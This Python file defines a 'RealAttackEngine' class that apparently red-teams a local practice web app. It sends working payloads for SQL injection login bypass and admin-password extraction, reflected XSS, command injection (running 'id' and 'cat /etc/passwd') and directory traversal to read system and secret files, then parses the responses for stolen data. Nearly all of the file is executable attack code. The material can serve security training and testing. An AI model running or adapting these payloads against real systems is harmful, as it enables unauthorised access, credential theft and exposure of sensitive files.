from typing import Dict, List, Optional, Tuple, Any
import requests
import re
from urllib.parse import urljoin, quote
import time

class RealAttackEngine:
    """Engine for performing real attacks against a web application"""
    
    def __init__(self, base_url: str = "http://localhost:5000"):
        self.base_url = base_url
        self.session = requests.Session()
        self.vulnerabilities_found: List[Dict] = []
        
    def test_sql_injection(self) -> Dict:
        """Test for SQL injection on login form"""
        payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "admin' --",
            "admin' #",
            "' UNION SELECT * FROM users --",
        ]
        
        vulnerable = False
        working_payload = None
        extracted_data = None
        
        for payload in payloads:
            try:
                response = self.session.post(
                    f"{self.base_url}/login",
                    data={"username": payload, "password": "anything"},
                    timeout=5
                )
                
                # Check if we bypassed authentication
                if "dashboard" in response.text or "Welcome" in response.text:
                    vulnerable = True
                    working_payload = payload
                    extracted_data = self._extract_user_data(payload)
                    break
                    
                # Check for SQL error messages (information disclosure)
                if "SQL" in response.text or "sqlite" in response.text.lower():
                    vulnerable = True
                    working_payload = payload
                    
            except Exception as e:
                continue
        
        result = {
            "vulnerability": "SQL Injection",
            "location": "/login",
            "parameter": "username",
            "vulnerable": vulnerable,
            "payload": working_payload,
            "severity": "Critical" if vulnerable else "None",
            "extracted_data": extracted_data
        }
        
        if vulnerable:
            self.vulnerabilities_found.append(result)
        
        return result
    
    def test_xss(self) -> Dict:
        """Test for XSS vulnerability on search form"""
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<body onload=alert('XSS')>",
            "\"><script>alert(String.fromCharCode(88,83,83))</script>",
        ]
        
        vulnerable = False
        working_payload = None
        
        for payload in xss_payloads:
            try:
                response = self.session.post(
                    f"{self.base_url}/search",
                    data={"search": payload},
                    timeout=5
                )
                
                # Check if payload is reflected without encoding
                if payload in response.text:
                    vulnerable = True
                    working_payload = payload
                    break
                    
            except Exception as e:
                continue
        
        result = {
            "vulnerability": "Cross-Site Scripting (XSS)",
            "location": "/search",
            "parameter": "search",
            "vulnerable": vulnerable,
            "payload": working_payload,
            "severity": "High" if vulnerable else "None",
            "exploitation": "Can steal cookies, session hijacking"
        }
        
        if vulnerable:
            self.vulnerabilities_found.append(result)
        
        return result
    
    def test_command_injection(self) -> Dict:
        """Test for command injection on ping tool"""
        payloads = [
            "127.0.0.1; id",
            "127.0.0.1 | whoami",
            "127.0.0.1 && cat /etc/passwd",
            "; ls -la",
            "| cat /etc/passwd",
        ]
        
        vulnerable = False
        working_payload = None
        extracted_data = None
        
        for payload in payloads:
            try:
                response = self.session.post(
                    f"{self.base_url}/ping",
                    data={"host": payload},
                    timeout=5
                )
                
                # Check for command output
                if "uid=" in response.text or "root:" in response.text:
                    vulnerable = True
                    working_payload = payload
                    # Extract the command output
                    match = re.search(r'(uid=.*)', response.text)
                    if match:
                        extracted_data = match.group(1)
                    break
                    
            except Exception as e:
                continue
        
        result = {
            "vulnerability": "Command Injection",
            "location": "/ping",
            "parameter": "host",
            "vulnerable": vulnerable,
            "payload": working_payload,
            "severity": "Critical" if vulnerable else "None",
            "extracted_data": extracted_data
        }
        
        if vulnerable:
            self.vulnerabilities_found.append(result)
        
        return result
    
    def test_directory_traversal(self) -> Dict:
        """Test for directory traversal on profile page"""
        payloads = [
            "../../etc/passwd",
            "../../../etc/passwd",
            "....//....//etc/passwd",
            "..%2f..%2fetc/passwd",
            "../../secret.txt",
        ]
        
        vulnerable = False
        working_payload = None
        extracted_data = None
        
        # First login to get a session
        self.session.post(
            f"{self.base_url}/login",
            data={"username": "test", "password": "test123"},
            timeout=5
        )
        
        for payload in payloads:
            try:
                response = self.session.get(
                    f"{self.base_url}/profile",
                    params={"file": payload},
                    timeout=5
                )
                
                # Check if we can read system files
                if "root:" in response.text or "FLAG{" in response.text:
                    vulnerable = True
                    working_payload = payload
                    extracted_data = "Access to system files confirmed"
                    break
                    
            except Exception as e:
                continue
        
        result = {
            "vulnerability": "Directory Traversal",
            "location": "/profile",
            "parameter": "file",
            "vulnerable": vulnerable,
            "payload": working_payload,
            "severity": "High" if vulnerable else "None",
            "extracted_data": extracted_data
        }
        
        if vulnerable:
            self.vulnerabilities_found.append(result)
        
        return result
    
    def _extract_user_data(self, sql_payload: str) -> Optional[Dict]:
        """Try to extract user data using SQL injection"""
        try:
            # Try to extract admin password
            admin_payload = "' UNION SELECT id, username, password, role FROM users WHERE username='admin" + "' --"
            response = self.session.post(
                f"{self.base_url}/login",
                data={"username": admin_payload, "password": "test"},
                timeout=5
            )
            
            # Look for password in response
            password_match = re.search(r'password[\"\']?\s*[:=]\s*([^\s<\"\']+)', response.text)
            if password_match:
                return {"admin_password": password_match.group(1)}
            
            return {"note": "SQL injection confirmed, attempting data extraction..."}
        except:
            return None
    
    def run_full_assessment(self) -> List[Dict]:
        """Run all vulnerability tests"""
        print("[Red Team] Starting vulnerability assessment...")
        
        results = []
        
        print("[Red Team] Testing SQL Injection...")
        results.append(self.test_sql_injection())
        
        print("[Red Team] Testing XSS...")
        results.append(self.test_xss())
        
        print("[Red Team] Testing Command Injection...")
        results.append(self.test_command_injection())
        
        print("[Red Team] Testing Directory Traversal...")
        results.append(self.test_directory_traversal())
        
        return results
    
    def get_vulnerabilities(self) -> List[Dict]:
        """Get all found vulnerabilities"""
        return self.vulnerabilities_found
    
    def execute_exploit(self, vulnerability_type: str, target: str) -> Dict:
        """Execute a specific exploit"""
        if vulnerability_type == "SQL_INJECTION":
            return self.test_sql_injection()
        elif vulnerability_type == "XSS":
            return self.test_xss()
        elif vulnerability_type == "COMMAND_INJECTION":
            return self.test_command_injection()
        elif vulnerability_type == "DIRECTORY_TRAVERSAL":
            return self.test_directory_traversal()
        else:
            return {"error": "Unknown vulnerability type"}
